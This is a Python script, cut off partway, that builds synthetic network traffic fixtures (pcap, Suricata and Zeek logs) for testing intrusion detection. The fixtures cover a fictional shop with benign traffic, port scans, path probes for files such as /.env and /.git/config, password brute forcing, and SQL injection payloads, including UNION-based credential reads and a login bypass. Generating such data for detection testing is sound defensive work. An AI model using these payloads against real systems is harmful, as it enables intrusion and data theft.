#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Generate a 200-transaction HTTP traffic fixture with native Suricata/Zeek
artifacts and a protocol-correct pcap.

Scenarios:
  benign, port_scan, brute_force, sql_injection, xss, abnormal_outbound
Plus DNS DGA / DNS tunnelling traffic (not counted in the 200 HTTP records).

The pcap is the actual native input for `suricata -r` / `zeek -r`; the EVE JSON
and Zeek TSV logs are pre-generated schema-compatible fixtures aligned to the
same flows (flow_id / uid / five-tuple / time).
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import ipaddress
import json
import random
import struct
import sys
import uuid
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone
from email.utils import formatdate
from pathlib import Path
from typing import Any, Iterable

# ---------------------------------------------------------------------------
# Dependencies
# ---------------------------------------------------------------------------

try:
    from scapy.all import DNS, DNSQR, DNSRR, Ether, IP, TCP, UDP, Raw, wrpcap
except ImportError:  # local workspace convenience
    _deps = Path(__file__).resolve().parent.parent / ".deps"
    if _deps.is_dir():
        sys.path.insert(0, str(_deps))
    from scapy.all import DNS, DNSQR, DNSRR, Ether, IP, TCP, UDP, Raw, wrpcap


# ---------------------------------------------------------------------------
# Constants and deterministic helpers
# ---------------------------------------------------------------------------

CST = timezone(timedelta(hours=8))
BASE = datetime(2026, 11, 15, 9, 0, 0, tzinfo=CST).timestamp()
RNG = random.Random(20261115)

SERVER_IP = "203.0.113.80"
SERVER_MAC = "00:1b:21:aa:10:50"
DNS_IP = "10.20.30.53"
DNS_MAC = "00:1b:21:aa:10:35"
GATEWAY_MAC = "00:50:56:ff:00:01"

B62 = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"

STATUS_REASON = {
    200: "OK",
    201: "Created",
    204: "No Content",
    301: "Moved Permanently",
    302: "Found",
    304: "Not Modified",
    400: "Bad Request",
    401: "Unauthorized",
    403: "Forbidden",
    404: "Not Found",
    405: "Method Not Allowed",
    429: "Too Many Requests",
    500: "Internal Server Error",
    502: "Bad Gateway",
    503: "Service Unavailable",
}

UA_CHROME = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)
UA_EDGE = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0"
)
UA_SAFARI = (
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/17.6 Safari/605.1.15"
)
UA_IPHONE = (
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) "
    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 "
    "Mobile/15E148 Safari/604.1"
)
UA_BOT = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
UA_CURL = "curl/8.4.0"
UA_PY = "python-requests/2.31.0"
UA_NMAP = "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"

INTERNAL_CLIENTS = ["10.20.30.21", "10.20.30.34", "10.20.30.52", "10.20.30.66"]
UA_BY_CLIENT = {
    "10.20.30.21": UA_CHROME,
    "10.20.30.34": UA_EDGE,
    "10.20.30.52": UA_SAFARI,
    "10.20.30.66": UA_IPHONE,
    "10.20.30.10": "kube-probe/1.29",
    "10.20.30.77": UA_CHROME,
}

CLIENT_MACS = {
    "10.20.30.10": "3c:52:82:1a:00:10",
    "10.20.30.21": "3c:52:82:1a:00:21",
    "10.20.30.34": "3c:52:82:1a:00:34",
    "10.20.30.52": "3c:52:82:1a:00:52",
    "10.20.30.66": "3c:52:82:1a:00:66",
    "10.20.30.77": "3c:52:82:1a:00:77",
    "10.20.30.88": "3c:52:82:1a:00:88",
    "192.0.2.200": "00:50:56:ff:00:01",
}

PROTO_NUM = {"TCP": 6, "UDP": 17}


def iso_utc(ts: float) -> str:
    return datetime.fromtimestamp(ts, timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f+0000")


def iso_cst(ts: float) -> str:
    return datetime.fromtimestamp(ts, CST).isoformat(timespec="milliseconds")


def zts(ts: float) -> str:
    return f"{ts:.6f}"


def zeek_open_time(ts: float) -> str:
    return datetime.fromtimestamp(ts, CST).strftime("%Y-%m-%d-%H-%M-%S")


def http_date(ts: float) -> str:
    return formatdate(ts, usegmt=True)


def uid_for(seed: str) -> str:
    n = int(hashlib.sha1(seed.encode("utf-8")).hexdigest(), 16)
    out = []
    for _ in range(17):
        out.append(B62[n % len(B62)])
        n //= len(B62)
    return "C" + "".join(reversed(out))


def flow_id_for(seed: str) -> int:
    return int(hashlib.sha1(("flow:" + seed).encode("utf-8")).hexdigest()[:16], 16) & 0x7FFFFFFFFFFFFFFF


def community_id(src_ip: str, sport: int, dst_ip: str, dport: int, proto: str) -> str:
    a = (ipaddress.ip_address(src_ip).packed, sport)
    b = (ipaddress.ip_address(dst_ip).packed, dport)
    if a > b:
        a, b = b, a
    raw = a[0] + struct.pack("!H", a[1]) + b[0] + struct.pack("!H", b[1]) + bytes([PROTO_NUM[proto]])
    digest = hashlib.sha1(raw).digest()
    return "1:" + base64.b64encode(digest).decode("ascii").rstrip("=")


def request_uuid(seed: str) -> str:
    raw = hashlib.md5(seed.encode("utf-8")).digest()
    return str(uuid.UUID(bytes=raw, version=4))


def is_internal(ip: str) -> bool:
    return ip.startswith("10.") or ip.startswith("192.168.") or ip.startswith("172.")


def mac_for(ip: str) -> str:
    if ip == SERVER_IP:
        return SERVER_MAC
    if ip == DNS_IP:
        return DNS_MAC
    return CLIENT_MACS.get(ip, GATEWAY_MAC)


def l2_dst_for(ip: str) -> str:
    return mac_for(ip)


class PortAllocator:
    def __init__(self) -> None:
        self._next: dict[str, int] = {}

    def get(self, src: str, start: int = 49152) -> int:
        if src not in self._next:
            self._next[src] = start + (int(hashlib.md5(src.encode()).hexdigest()[:4], 16) % 5000)
        value = self._next[src]
        if value > 65000:
            value = start
        self._next[src] = value + 1
        return value


PORTS = PortAllocator()


# ---------------------------------------------------------------------------
# Data records
# ---------------------------------------------------------------------------


@dataclass
class HttpTxn:
    seq: int
    ts: float  # flow start / SYN
    src_ip: str
    src_port: int
    dst_ip: str
    dst_port: int
    method: str
    host: str
    uri: str
    req_headers: list[tuple[str, str]]
    req_body: bytes
    status: int
    resp_reason: str
    resp_headers: list[tuple[str, str]]
    resp_body: bytes
    content_type_req: str
    content_type_resp: str
    scenario: str
    attack_type: str
    label: str
    success: str
    severity: int
    note: str
    uid: str
    flow_id: int
    community_id: str
    request_id: str
    ua: str
    referer: str
    http_ts: float = 0.0
    stats: dict[str, Any] = field(default_factory=dict)
    http_id: str = ""


@dataclass
class DnsTxn:
    seq: int
    ts: float
    src_ip: str
    src_port: int
    dst_ip: str
    query: str
    qtype: str
    qtype_num: int
    trans_id: int
    rcode: str
    answers: list[str]
    ttls: list[int]
    scenario: str
    attack_type: str
    label: str
    success: str
    note: str
    uid: str
    flow_id: int
    community_id: str
    query_ts: float = 0.0
    resp_ts: float = 0.0
    query_len: int = 0
    resp_len: int = 0
    dns_id: str = ""


@dataclass
class ScanFlow:
    seq: int
    ts: float
    src_ip: str
    src_port: int
    dst_ip: str
    dst_port: int
    state: str
    history: str
    duration: float
    orig_pkts: int
    resp_pkts: int
    orig_ip_bytes: int
    resp_ip_bytes: int
    uid: str
    flow_id: int
    community_id: str


HTTP_TXNS: list[HttpTxn] = []
DNS_TXNS: list[DnsTxn] = []
SCAN_FLOWS: list[ScanFlow] = []
ALL_PACKETS: list[Any] = []
ALERTS: list[dict[str, Any]] = []


# ---------------------------------------------------------------------------
# HTTP helpers
# ---------------------------------------------------------------------------


def _b(value: str | bytes) -> bytes:
    return value.encode("utf-8") if isinstance(value, str) else value


def html_page(title: str, content: str = "") -> bytes:
    return (
        "<!doctype html>\n"
        '<html lang="zh-CN"><head><meta charset="utf-8">'
        '<meta name="viewport" content="width=device-width,initial-scale=1">'
        f"<title>{title} - 云集商城</title>"
        '<link rel="stylesheet" href="/static/css/app.7f3c2a.css">'
        "</head><body>"
        '<header><a href="/">云集商城</a> <a href="/cart">购物车</a> '
        '<a href="/login">登录</a></header>'
        f"<main><h1>{title}</h1>{content}</main>"
        '<footer>© 2026 云集商城 · 沪ICP备2026000000号</footer>'
        "</body></html>"
    ).encode("utf-8")


def json_body(obj: Any) -> bytes:
    return json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode("utf-8")


def default_body(status: int, content_type: str, uri: str) -> bytes:
    if status in (204, 304):
        return b""
    if status == 302:
        return b""
    if status == 429:
        return json_body({"code": 429, "message": "too many requests", "retry_after": 60})
    if status == 401:
        return json_body({"code": 401, "message": "invalid username or password"})
    if status == 403:
        return html_page("请求被拦截", "<p>Request blocked by security policy. Reference: WAF-20261115-001.</p>")
    if status == 404:
        return html_page("页面不存在", "<p>您访问的资源不存在或已被删除。</p>")
    if status >= 500:
        return html_page("服务暂时不可用", "<p>请稍后重试。</p>")
    if status == 201:
        return json_body({"code": 0, "message": "created", "id": 202611150001})
    if "json" in content_type:
        return json_body({"code": 0, "message": "ok", "data": {"items": [], "total": 0}})
    if "css" in content_type:
        return (
            ":root{--brand:#e93b3d;--text:#222;--bg:#f6f6f6}"
            "body{margin:0;font:14px/1.6 -apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif;"
            "color:var(--text);background:var(--bg)}header{display:flex;gap:24px;padding:16px 32px;"
            "background:#fff;border-bottom:1px solid #eee}header a{color:var(--text);text-decoration:none}"
            "main{max-width:1180px;margin:24px auto;padding:0 16px}.card{background:#fff;border-radius:8px;"
            "padding:16px;box-shadow:0 1px 3px rgba(0,0,0,.06)}.price{color:var(--brand);font-size:20px}"
            "@media(max-width:640px){header{padding:12px 16px}main{margin:12px auto}}"
        ).encode()
    if "javascript" in content_type:
        return (
            "(function(){'use strict';var cart={items:[],total:0};"
            "function add(id,qty){cart.items.push({id:id,qty:qty||1});render();}"
            "function render(){var n=cart.items.reduce(function(a,b){return a+b.qty},0);"
            "var el=document.querySelector('[data-cart-count]');if(el){el.textContent=n;}}"
            "document.addEventListener('click',function(e){var t=e.target.closest('[data-add]');"
            "if(t){e.preventDefault();add(t.getAttribute('data-add'),1);}});"
            "window.__SHOP__={version:'2.8.1',add:add};})();"
        ).encode()
    if "xml" in content_type:
        return (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">'
            "<url><loc>https://shop.example.com/</loc><lastmod>2026-11-14</lastmod></url>"
            "<url><loc>https://shop.example.com/category/shoes</loc></url>"
            "</urlset>"
        ).encode()
    if "text/plain" in content_type:
        return b"User-agent: *\nDisallow: /admin/\nDisallow: /api/v1/internal/\nSitemap: https://shop.example.com/sitemap.xml\n"
    return html_page("云集商城", "<p>精选好物，限时优惠。</p>")


def add_http(
    *,
    ts: float,
    src_ip: str,
    method: str,
    host: str,
    uri: str,
    status: int = 200,
    req_body: str | bytes = b"",
    resp_body: str | bytes | None = None,
    content_type_req: str = "",
    content_type_resp: str = "",
    referer: str = "",
    cookie: str = "",
    ua: str = "",
    dst_ip: str = SERVER_IP,
    dst_port: int | None = None,
    extra_req_headers: Iterable[tuple[str, str]] = (),
    extra_resp_headers: Iterable[tuple[str, str]] = (),
    scenario: str = "benign",
    attack_type: str = "none",
    label: str = "benign",
    success: str = "no",
    severity: int = 0,
    note: str = "",
    extra_latency: float = 0.0,
) -> HttpTxn:
    seq = len(HTTP_TXNS)
    if dst_port is None:
        if host.startswith("api.") or host.startswith("admin."):
            dst_port = 8080
        else:
            dst_port = 80
    src_port = PORTS.get(src_ip, start=40000 if scenario == "port_scan" else 49152)
    if not ua:
        ua = UA_BY_CLIENT.get(src_ip, UA_CHROME)
    if not content_type_resp:
        content_type_resp = "text/html; charset=utf-8"
    body_req = _b(req_body)
    if resp_body is None:
        body_resp = default_body(status, content_type_resp, uri)
    else:
        body_resp = _b(resp_body)
    if status in (204, 304):
        body_resp = b""
    if not referer and method == "GET" and scenario == "benign" and RNG.random() < 0.45:
        referer = f"http://{host}/"

    req_headers = [
        ("Host", host),
        ("User-Agent", ua),
        ("Accept", "application/json, text/plain, */*" if "api." in host else
                   "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"),
        ("Accept-Language", "zh-CN,zh;q=0.9,en;q=0.8"),
        ("Accept-Encoding", "gzip, deflate"),
    ]
    if referer:
        req_headers.append(("Referer", referer))
    if cookie:
        req_headers.append(("Cookie", cookie))
    if body_req:
        req_headers.append(("Content-Type", content_type_req or "application/x-www-form-urlencoded"))
        req_headers.append(("Content-Length", str(len(body_req))))
    req_headers.extend(extra_req_headers)
    req_id = request_uuid(f"http-{seq}-{src_ip}-{uri[:40]}")
    req_headers.append(("X-Request-ID", req_id))
    req_headers.append(("Connection", "close"))

    resp_headers = [
        ("Date", http_date(ts + 0.03)),
        ("Server", "nginx/1.24.0 (Ubuntu)"),
        ("Content-Type", content_type_resp),
    ]
    if status not in (204, 304):
        # Content-Length describes the representation; HEAD still sends no body.
        resp_headers.append(("Content-Length", str(len(body_resp))))
    resp_headers.extend(extra_resp_headers)
    resp_headers.append(("X-Request-ID", req_id))
    resp_headers.append(("Connection", "close"))

    txn = HttpTxn(
        seq=seq,
        ts=ts,
        src_ip=src_ip,
        src_port=src_port,
        dst_ip=dst_ip,
        dst_port=dst_port,
        method=method,
        host=host,
        uri=uri,
        req_headers=req_headers,
        req_body=body_req,
        status=status,
        resp_reason=STATUS_REASON.get(status, "Unknown"),
        resp_headers=resp_headers,
        resp_body=body_resp,
        content_type_req=content_type_req if body_req else "",
        content_type_resp=content_type_resp,
        scenario=scenario,
        attack_type=attack_type,
        label=label,
        success=success,
        severity=severity,
        note=note,
        uid=uid_for(f"http-{seq}-{src_ip}-{ts:.6f}"),
        flow_id=flow_id_for(f"http-{seq}-{src_ip}-{ts:.6f}"),
        community_id=community_id(src_ip, src_port, dst_ip, dst_port, "TCP"),
        request_id=req_id,
        ua=ua,
        referer=referer,
        http_ts=ts + 0.03 + extra_latency,
        stats={"extra_latency": extra_latency},
    )
    HTTP_TXNS.append(txn)
    return txn


def build_request(txn: HttpTxn) -> bytes:
    lines = [f"{txn.method} {txn.uri} HTTP/1.1"]
    lines.extend(f"{k}: {v}" for k, v in txn.req_headers)
    return ("\r\n".join(lines) + "\r\n\r\n").encode("utf-8") + txn.req_body


def build_response(txn: HttpTxn) -> tuple[bytes, bytes]:
    lines = [f"HTTP/1.1 {txn.status} {txn.resp_reason}"]
    lines.extend(f"{k}: {v}" for k, v in txn.resp_headers)
    head = ("\r\n".join(lines) + "\r\n\r\n").encode("utf-8")
    wire_body = b"" if txn.method == "HEAD" else txn.resp_body
    return head, wire_body


# ---------------------------------------------------------------------------
# Benign traffic (80)
# ---------------------------------------------------------------------------


def _order_json() -> bytes:
    return json_body(
        {
            "code": 0,
            "message": "created",
            "data": {
                "order_id": "202611150001",
                "status": "pending_payment",
                "amount": 399.0,
                "currency": "CNY",
            },
        }
    )


def build_benign() -> None:
    templates = [
        ("GET", "shop.example.com", "/", 200, "text/html; charset=utf-8", ""),
        ("GET", "shop.example.com", "/category/shoes?page=2&sort=price_asc", 200, "text/html; charset=utf-8", ""),
        ("GET", "shop.example.com", "/product/10231", 200, "text/html; charset=utf-8", ""),
        ("GET", "shop.example.com", "/search?q=%E8%BF%90%E5%8A%A8%E9%9E%8B&page=1", 200, "text/html; charset=utf-8", ""),
        ("GET", "shop.example.com", "/cart", 200, "text/html; charset=utf-8", ""),
        ("GET", "shop.example.com", "/api/v1/products?page=1&size=20", 200, "application/json; charset=utf-8", ""),
        ("POST", "api.example.com", "/api/v1/orders", 201, "application/json; charset=utf-8", '{"product_id":10231,"quantity":1,"coupon":"NOV50"}'),
        ("GET", "static.example.com", "/static/css/app.7f3c2a.css", 200, "text/css; charset=utf-8", ""),
        ("GET", "static.example.com", "/static/js/vendor.9a1b2c.js", 200, "application/javascript; charset=utf-8", ""),
        ("POST", "shop.example.com", "/login", 302, "text/html; charset=utf-8", "username=li.wei&password=Cloud%402026&remember=1"),
        ("GET", "api.example.com", "/api/v1/user/profile", 200, "application/json; charset=utf-8", ""),
        ("GET", "shop.example.com", "/orders/202611150001", 200, "text/html; charset=utf-8", ""),
        ("GET", "shop.example.com", "/blog/2026/11/shopping-guide", 200, "text/html; charset=utf-8", ""),
        ("GET", "shop.example.com", "/robots.txt", 200, "text/plain; charset=utf-8", ""),
        ("GET", "shop.example.com", "/sitemap.xml", 200, "application/xml; charset=utf-8", ""),
        ("HEAD", "shop.example.com", "/", 200, "text/html; charset=utf-8", ""),
        ("GET", "shop.example.com", "/favicon.ico", 404, "text/html; charset=utf-8", ""),
        ("GET", "shop.example.com", "/api/v1/cart/items", 200, "application/json; charset=utf-8", ""),
        ("GET", "shop.example.com", "/healthz", 200, "application/json; charset=utf-8", ""),
        ("GET", "shop.example.com", "/product/10231/reviews?page=1", 304, "text/html; charset=utf-8", ""),
    ]
    for i in range(80):
        if i % 19 == 0:
            src = "10.20.30.10"
            method, host, uri, status, ctype, body = (
                "GET", "shop.example.com", "/healthz", 200, "application/json; charset=utf-8", ""
            )
            ua = "kube-probe/1.29"
            ref = ""
        elif i % 23 == 0:
            src = "192.0.2.200"
            method, host, uri, status, ctype, body = (
                "GET", "shop.example.com", "/robots.txt", 200, "text/plain; charset=utf-8", ""
            )
            ua = UA_BOT
            ref = ""
        else:
            src = INTERNAL_CLIENTS[i % len(INTERNAL_CLIENTS)]
            method, host, uri, status, ctype, body = templates[i % len(templates)]
            ua = UA_BY_CLIENT[src]
            ref = f"http://{host}/" if method == "GET" and i % 3 else ""
        ts = BASE + i * 33 + RNG.uniform(0.2, 7.0)
        cookie = "sessionid=s%3A" + hashlib.sha1(f"benign-{i}".encode()).hexdigest()[:24] + "; cart=1"
        extra_resp: list[tuple[str, str]] = []
        if status == 302:
            extra_resp.append(("Location", "/account"))
            extra_resp.append(("Set-Cookie", "sessionid=s%3A" + hashlib.sha1(f"login-{i}".encode()).hexdigest()[:24] + "; Path=/; HttpOnly"))
        if status == 304:
            extra_resp.append(("ETag", '"a91f3c2"'))
        if uri == "/api/v1/orders" and method == "POST":
            resp = _order_json()
        elif uri == "/healthz":
            resp = json_body({"status": "ok", "version": "2.8.1", "uptime_seconds": 348122})
        elif uri == "/api/v1/user/profile":
            resp = json_body({"code": 0, "data": {"id": 10021, "name": "李伟", "vip": "gold"}})
        elif uri == "/api/v1/cart/items":
            resp = json_body({"code": 0, "data": {"items": [{"sku": "SH-10231", "qty": 1}], "total": 399.0}})
        elif uri.startswith("/api/v1/products"):
            resp = json_body({"code": 0, "data": {"items": [{"id": 10231, "name": "轻量跑鞋", "price": 399.0}], "total": 128}})
        elif uri == "/orders/202611150001":
            resp = html_page("订单详情", "<p>订单号 202611150001 · 待付款</p>")
        elif uri.startswith("/blog/"):
            resp = html_page("双十一选购指南", "<article><p>跑鞋、外套与配件的搭配建议。</p></article>")
        elif uri == "/category/shoes?page=2&sort=price_asc":
            resp = html_page("运动鞋", "<div class='card'>共 128 件商品</div>")
        elif uri == "/product/10231":
            resp = html_page("轻量跑鞋", "<p class='price'>¥399.00</p><button data-add='10231'>加入购物车</button>")
        elif uri == "/search?q=%E8%BF%90%E5%8A%A8%E9%9E%8B&page=1":
            resp = html_page("搜索结果", "<p>找到 36 件与“运动鞋”相关的商品</p>")
        elif uri == "/product/10231/reviews?page=1":
            resp = b""
        else:
            resp = None

        add_http(
            ts=ts,
            src_ip=src,
            method=method,
            host=host,
            uri=uri,
            status=status,
            req_body=body,
            resp_body=resp,
            content_type_req="application/json" if body.startswith("{") else "application/x-www-form-urlencoded",
            content_type_resp=ctype,
            referer=ref,
            cookie=cookie,
            ua=ua,
            extra_resp_headers=extra_resp,
            scenario="benign",
            attack_type="none",
            label="benign",
            success="no",
            severity=0,
            note="正常业务访问",
        )


# ---------------------------------------------------------------------------
# Port scan (150 SYNs + 20 HTTP probes)
# ---------------------------------------------------------------------------


def build_scan_packets(ts: float, src_ip: str, sport: int, dst_ip: str, dport: int) -> tuple[list[Any], ScanFlow]:
    seq = len(SCAN_FLOWS)
    c_isn = RNG.randrange(1, 2**31)
    open_port = dport in (80, 8080)
    uid = uid_for(f"scan-{seq}-{src_ip}-{dport}-{ts:.6f}")
    fid = flow_id_for(f"scan-{seq}-{src_ip}-{dport}-{ts:.6f}")
    cid = community_id(src_ip, sport, dst_ip, dport, "TCP")
    syn = (
        Ether(src=mac_for(src_ip), dst=mac_for(dst_ip))
        / IP(src=src_ip, dst=dst_ip, ttl=54, flags="DF")
        / TCP(sport=sport, dport=dport, flags="S", seq=c_isn, window=1024,
              options=[("MSS", 1460), ("SAckOK", b""), ("WScale", 10)])
        / Raw(b"")
    )
    syn.time = ts
    if open_port:
        synack = (
            Ether(src=mac_for(dst_ip), dst=mac_for(src_ip))
            / IP(src=dst_ip, dst=src_ip, ttl=64, flags="DF")
            / TCP(sport=dport, dport=sport, flags="SA", seq=RNG.randrange(1, 2**31),
                  ack=(c_isn + 1) % 2**32, window=65535,
                  options=[("MSS", 1460), ("SAckOK", b""), ("WScale", 7)])
            / Raw(b"")
        )
        synack.time = ts + 0.005
        rst = (
            Ether(src=mac_for(src_ip), dst=mac_for(dst_ip))
            / IP(src=src_ip, dst=dst_ip, ttl=54, flags="DF")
            / TCP(sport=sport, dport=dport, flags="R", seq=c_isn + 1, window=0)
            / Raw(b"")
        )
        rst.time = ts + 0.006
        pkts = [syn, synack, rst]
        state, history, duration = "RSTO", "ShR", 0.006
        orig_pkts, resp_pkts = 2, 1
    else:
        rst = (
            Ether(src=mac_for(dst_ip), dst=mac_for(src_ip))
            / IP(src=dst_ip, dst=src_ip, ttl=64, flags="DF")
            / TCP(sport=dport, dport=sport, flags="RA", seq=0, ack=(c_isn + 1) % 2**32, window=0)
            / Raw(b"")
        )
        rst.time = ts + 0.004
        pkts = [syn, rst]
        state, history, duration = "REJ", "Sr", 0.004
        orig_pkts, resp_pkts = 1, 1
    flow = ScanFlow(
        seq=seq,
        ts=ts,
        src_ip=src_ip,
        src_port=sport,
        dst_ip=dst_ip,
        dst_port=dport,
        state=state,
        history=history,
        duration=duration,
        orig_pkts=orig_pkts,
        resp_pkts=resp_pkts,
        orig_ip_bytes=sum(len(bytes(p[IP])) for p in pkts if p[IP].src == src_ip),
        resp_ip_bytes=sum(len(bytes(p[IP])) for p in pkts if p[IP].src == dst_ip),
        uid=uid,
        flow_id=fid,
        community_id=cid,
    )
    SCAN_FLOWS.append(flow)
    return pkts, flow


def build_port_scan() -> None:
    start = BASE + 10 * 60
    attacker = "198.51.100.23"
    ports = list(range(1, 1025))
    RNG.shuffle(ports)
    common = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995,
              1433, 1521, 2049, 2375, 3306, 3389, 5432, 5900, 6379, 8000, 8080,
              8443, 9200, 11211, 27017]
    ports = common + [p for p in ports if p not in common]
    ports = ports[:150]
    for i, port in enumerate(ports):
        sport = 40000 + i
        ts = start + i * 0.08
        pkts, _ = build_scan_packets(ts, attacker, sport, SERVER_IP, port)
        ALL_PACKETS.extend(pkts)

    probe_start = start + 14.0
    probes = [
        ("/", 200, "text/html; charset=utf-8"),
        ("/admin", 403, "text/html; charset=utf-8"),
        ("/.env", 403, "text/html; charset=utf-8"),
        ("/nginx_status", 403, "text/html; charset=utf-8"),
        ("/phpmyadmin/", 404, "text/html; charset=utf-8"),
        ("/actuator/env", 404, "text/html; charset=utf-8"),
        ("/.git/config", 403, "text/html; charset=utf-8"),
        ("/backup.zip", 404, "text/html; charset=utf-8"),
        ("/config.php.bak", 404, "text/html; charset=utf-8"),
        ("/wp-login.php", 404, "text/html; charset=utf-8"),
        ("/api/v1/users", 401, "application/json; charset=utf-8"),
        ("/api/v1/orders?limit=1000", 403, "application/json; charset=utf-8"),
        ("/console", 404, "text/html; charset=utf-8"),
        ("/manager/html", 404, "text/html; charset=utf-8"),
        ("/solr/admin/cores", 404, "text/html; charset=utf-8"),
        ("/druid/index.html", 404, "text/html; charset=utf-8"),
        ("/swagger-ui/index.html", 200, "text/html; charset=utf-8"),
        ("/v2/api-docs", 200, "application/json; charset=utf-8"),
        ("/metrics", 403, "text/plain; charset=utf-8"),
        ("/healthz", 200, "application/json; charset=utf-8"),
    ]
    for i, (uri, status, ctype) in enumerate(probes):
        if uri in ("/swagger-ui/index.html",):
            body = html_page("API Docs", "<p>OpenAPI 3.0 · internal gateway</p>")
        elif uri == "/v2/api-docs":
            body = json_body({"swagger": "2.0", "info": {"title": "shop-api", "version": "2.8.1"}, "paths": {"/orders": {}, "/users": {}}})
        elif uri == "/healthz":
            body = json_body({"status": "ok", "version": "2.8.1"})
        else:
            body = None
        add_http(
            ts=probe_start + i * 1.7 + RNG.uniform(0, 0.8),
            src_ip=attacker,
            method="GET",
            host="shop.example.com",
            uri=uri,
            status=status,
            resp_body=body,
            content_type_resp=ctype,
            ua=UA_NMAP if i == 0 else UA_CURL,
            dst_port=8080 if i % 3 == 0 else 80,
            scenario="port_scan",
            attack_type="scan",
            label="malicious",
            success="yes" if status == 200 else "no",
            severity=2,
            note="扫描后的 Web 路径探测" + ("，发现接口文档" if status == 200 and uri in ("/swagger-ui/index.html", "/v2/api-docs") else ""),
        )


# ---------------------------------------------------------------------------
# Brute force (30)
# ---------------------------------------------------------------------------


def build_bruteforce() -> None:
    attackers = ["198.51.100.45", "198.51.100.46", "198.51.100.47"]
    users = ["admin", "root", "administrator", "operator", "test", "sysadmin", "webadmin", "admin", "admin", "admin"]
    passwords = ["admin123", "P@ssw0rd", "123456", "qwerty", "letmein", "Admin@2026", "shop@123", "root123", "password", "admin888"]
    uas = [UA_PY, UA_CHROME, UA_CURL]
    start = BASE + 15 * 60
    total = 0
    for ai, attacker in enumerate(attackers):
        for j in range(10):
            total += 1
            if ai < 2 and j == 9:
                status = 429
                success = "no"
                note = "连续失败触发账户/IP 限速"
            elif ai == 2 and j == 9:
                status = 302
                success = "yes"
                note = "弱口令命中，登录成功"
            else:
                status = 401
                success = "no"
                note = "登录失败"
            body = f"username={users[j]}&password={passwords[j]}&remember=0"
            extra = []
            if status == 302:
                extra = [
                    ("Location", "/account"),
                    ("Set-Cookie", "sessionid=s%3A" + hashlib.sha1(f"bf-{ai}-{j}".encode()).hexdigest()[:24] + "; Path=/; HttpOnly"),
                ]
            elif status == 429:
                extra = [("Retry-After", "60")]
            resp = None
            if status == 302:
                resp = b""
            add_http(
                ts=start + ai * 25 + j * 1.9 + RNG.uniform(0, 0.4),
                src_ip=attacker,
                method="POST",
                host="shop.example.com",
                uri="/login",
                status=status,
                req_body=body,
                resp_body=resp,
                content_type_req="application/x-www-form-urlencoded",
                content_type_resp="text/html; charset=utf-8" if status == 302 else "application/json; charset=utf-8",
                referer="http://shop.example.com/login",
                ua=uas[ai],
                extra_resp_headers=extra,
                scenario="brute_force",
                attack_type="brute_force",
                label="malicious",
                success=success,
                severity=1 if status == 302 else 2,
                note=note,
            )
    assert total == 30


# ---------------------------------------------------------------------------
# SQL injection (25)
# ---------------------------------------------------------------------------


def sqli_error() -> bytes:
    return (
        "<!doctype html><html><head><title>500 Internal Server Error</title></head>"
        "<body><h1>Internal Server Error</h1>"
        "<p>SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error "
        "in your SQL syntax; check the manual that corresponds to your MySQL server "
        "version for the right syntax to use near ''' at line 1</p></body></html>"
    ).encode()


def leaked_products() -> bytes:
    return html_page(
        "商品列表",
        "<div class='card'><p>1 product found</p>"
        "<p>sku=SH-10231 · name=轻量跑鞋 · price=399.00</p>"
        "<p>admin:$2y$10$Q2x1c3Rlcg9v...</p></div>",
    )


def build_sqli() -> None:
    start = BASE + 22 * 60
    rows = [
        # src, method, host, uri, body, status, ctype, body_resp, success, latency, note
        ("198.51.100.77", "GET", "shop.example.com", "/product?id=1%27%20OR%20%271%27%3D%271", b"", 200, "text/html; charset=utf-8", leaked_products(), "yes", 0.0, "布尔盲注，返回全部商品"),
        ("198.51.100.77", "GET", "shop.example.com", "/product?id=1%20AND%201%3D1", b"", 200, "text/html; charset=utf-8", leaked_products(), "yes", 0.0, "布尔真条件"),
        ("198.51.100.77", "GET", "shop.example.com", "/product?id=1%20AND%201%3D2", b"", 200, "text/html; charset=utf-8", html_page("商品列表", "<p>0 products found</p>"), "no", 0.0, "布尔假条件对照"),
        ("198.51.100.77", "GET", "shop.example.com", "/product?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", b"", 200, "text/html; charset=utf-8", leaked_products(), "yes", 0.0, "UNION 联合查询读取用户表"),
        ("198.51.100.77", "GET", "shop.example.com", "/product?id=1%27%20AND%20SLEEP(5)--", b"", 200, "text/html; charset=utf-8", leaked_products(), "unknown", 5.1, "时间盲注，响应延迟约 5 秒"),
        ("198.51.100.77", "POST", "shop.example.com", "/login", b"username=admin'-- -&password=x", 302, "text/html; charset=utf-8", b"", "yes", 0.0, "SQL 注释绕过登录"),
        ("198.51.100.77", "GET", "shop.example.com", "/search?q=test%27%20UNION%20SELECT%20NULL,version()--", b"", 200, "text/html; charset=utf-8", html_page("搜索结果", "<p>MySQL 8.0.36-0ubuntu0.22.04.1</p>"), "yes", 0.0, "UNION 查询数据库版本"),
